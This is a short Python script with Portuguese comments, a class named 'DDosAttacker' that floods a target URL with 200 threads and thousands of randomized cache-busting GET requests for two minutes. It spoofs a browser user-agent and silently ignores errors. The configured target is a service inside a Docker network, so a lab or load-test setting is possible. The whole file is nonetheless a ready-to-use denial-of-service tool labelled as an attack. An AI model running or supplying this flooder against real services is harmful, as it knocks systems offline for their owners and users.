import requests
import threading
import time
import random
import logging
from queue import Queue

# Configuração agressiva
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)

class DDosAttacker:
    def __init__(self, target_url, num_threads=200, duration=120):
        self.target_url = target_url
        self.num_threads = num_threads
        self.duration = duration
        self.request_queue = Queue()
        self.session = requests.Session()
        self.session.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
            "Accept-Language": "en-US,en;q=0.9",
            "Connection": "keep-alive"
        })

    def worker(self):
        while not self.request_queue.empty():
            try:
                url = self.request_queue.get()
                self.session.get(url, timeout=2)
            except:
                pass
            finally:
                self.request_queue.task_done()

    def generate_urls(self):
        """Gera URLs com parâmetros aleatórios para evitar cache"""
        for _ in range(10000):  # 10k URLs únicas
            rand = random.randint(1, 10**6)
            yield f"{self.target_url}?rand={rand}&attack=true"

    def attack(self):
        logger.info(f"🔥 Iniciando ataque DDoS em {self.target_url}")
        logger.info(f"Threads: {self.num_threads} | Duração: {self.duration}s")
        
        # Preenche fila com URLs
        for url in self.generate_urls():
            self.request_queue.put(url)

        # Dispara threads
        threads = []
        for i in range(self.num_threads):
            t = threading.Thread(target=self.worker)
            t.daemon = True
            t.start()
            threads.append(t)

        # Mantém ataque pelo tempo definido
        time.sleep(self.duration)
        
        logger.info("✅ Ataque concluído")

if __name__ == "__main__":
    # Configuração direta (altere conforme necessidade)
    TARGET = "http://api:5000/api/v1/data"  # Alvo dentro do Docker
    ATTACK_DURATION = 120                   # 2 minutos
    THREADS = 200                           # Threads paralelas

    attacker = DDosAttacker(TARGET, THREADS, ATTACK_DURATION)
    attacker.attack()